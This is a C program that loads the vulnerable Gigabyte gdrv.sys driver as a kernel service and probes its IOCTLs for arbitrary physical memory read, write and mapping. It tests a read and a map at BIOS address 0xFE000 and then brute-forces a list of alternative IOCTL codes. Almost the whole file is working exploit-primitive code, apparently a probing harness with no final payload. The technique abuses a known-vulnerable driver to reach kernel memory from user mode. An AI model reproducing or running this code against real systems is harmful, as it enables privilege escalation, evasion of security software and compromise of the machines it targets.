#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#pragma comment(lib, "advapi32.lib")

/* gdrv.sys IOCTL codes from public CVE analysis:
 * Device: \\.\GIO
 * 0xC3502004 - Map physical memory section  
 * 0xC3502008 - Unmap physical memory section
 * 0xC350200C - Read physical memory (copy)
 * 0xC3502010 - Write physical memory (copy)
 */
#define GDRV_MAP    0xC3502004
#define GDRV_UNMAP  0xC3502008  
#define GDRV_READ   0xC350200C
#define GDRV_WRITE  0xC3502010

#pragma pack(push, 1)
struct GDRV_RW {
    ULONG64 PhysAddr;
    ULONG64 UserBuf;    /* virtual address in user space */
    ULONG   Size;
    ULONG   Pad;
};

struct GDRV_MAP_INFO {
    ULONG64 PhysAddr;
    ULONG64 Length;
    ULONG64 UserAddr;   /* output: mapped VA */
};
#pragma pack(pop)

int main() {
    /* Load gdrv */
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    wchar_t path[MAX_PATH]; GetModuleFileNameW(NULL, path, MAX_PATH);
    wchar_t* s = wcsrchr(path, L'\\'); if (s) *(s+1)=0;
    wcscat_s(path, L"gdrv.sys");
    SC_HANDLE svc = CreateServiceW(scm, L"GdrvRW", L"GdrvRW", SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, path, NULL,NULL,NULL,NULL,NULL);
    if (!svc) svc = OpenServiceW(scm, L"GdrvRW", SERVICE_ALL_ACCESS);
    if (svc) { StartServiceW(svc, 0, NULL); CloseServiceHandle(svc); }
    CloseServiceHandle(scm);
    Sleep(500);

    HANDLE h = CreateFileA("\\\\.\\GIO", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    printf("GIO device: %p (err=%lu)\n", h, GetLastError());
    if (h == INVALID_HANDLE_VALUE) { printf("FAIL\n"); goto cleanup; }

    /* Test physical memory read */
    printf("\n=== Testing GDRV_READ (0xC350200C) ===\n");
    {
        BYTE buf[64] = {0};
        GDRV_RW rw = {0};
        rw.PhysAddr = 0xFE000;  /* BIOS area */
        rw.UserBuf = (ULONG64)buf;
        rw.Size = 32;
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, GDRV_READ, &rw, sizeof rw, &rw, sizeof rw, &ret, NULL);
        printf("Read 0xFE000: ok=%d err=%lu\n", ok, GetLastError());
        if (ok) {
            printf("Data: ");
            for (int i = 0; i < 32; i++) printf("%02X ", buf[i]);
            printf("\n");
        }
    }

    /* Test map physical */
    printf("\n=== Testing GDRV_MAP (0xC3502004) ===\n");
    {
        GDRV_MAP_INFO mi = {0};
        mi.PhysAddr = 0xFE000;
        mi.Length = 0x1000;
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, GDRV_MAP, &mi, sizeof mi, &mi, sizeof mi, &ret, NULL);
        printf("Map 0xFE000: ok=%d err=%lu mapped=0x%llX\n", ok, GetLastError(), mi.UserAddr);
        if (ok && mi.UserAddr) {
            BYTE* mapped = (BYTE*)(uintptr_t)mi.UserAddr;
            printf("Mapped data: %02X %02X %02X %02X\n", mapped[0], mapped[1], mapped[2], mapped[3]);
            /* Unmap */
            DeviceIoControl(h, GDRV_UNMAP, &mi, sizeof mi, &mi, sizeof mi, &ret, NULL);
        }
    }

    /* Try alternate IOCTL codes if above didn't work */
    printf("\n=== Brute force IOCTLs ===\n");
    {
        BYTE buf[64] = {0xCC, 0xCC, 0xCC, 0xCC};
        uint32_t ioctls[] = { 0xC3502000, 0xC3502004, 0xC3502008, 0xC350200C, 0xC3502010, 
                              0xC3502014, 0xC3502018, 0xC350201C, 0xC3502020,
                              0x9C402004, 0x9C402008, 0x9C40200C, 0x9C402010 };
        for (int i = 0; i < sizeof(ioctls)/sizeof(ioctls[0]); i++) {
            BYTE input[32] = {0};
            *(uint64_t*)(input + 0) = 0xFE000;
            *(uint64_t*)(input + 8) = (uint64_t)buf;
            *(uint32_t*)(input + 16) = 16;
            DWORD ret = 0;
            BOOL ok = DeviceIoControl(h, ioctls[i], input, 24, input, 24, &ret, NULL);
            if (ok) {
                printf("IOCTL 0x%08X: OK! ret=%lu buf=%02X%02X%02X%02X\n", ioctls[i], ret, buf[0], buf[1], buf[2], buf[3]);
            }
        }
    }

    CloseHandle(h);
cleanup:
    scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    svc = OpenServiceW(scm, L"GdrvRW", SERVICE_STOP|DELETE);
    if (svc) { SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss); DeleteService(svc); CloseServiceHandle(svc); }
    CloseServiceHandle(scm);
    return 0;
}
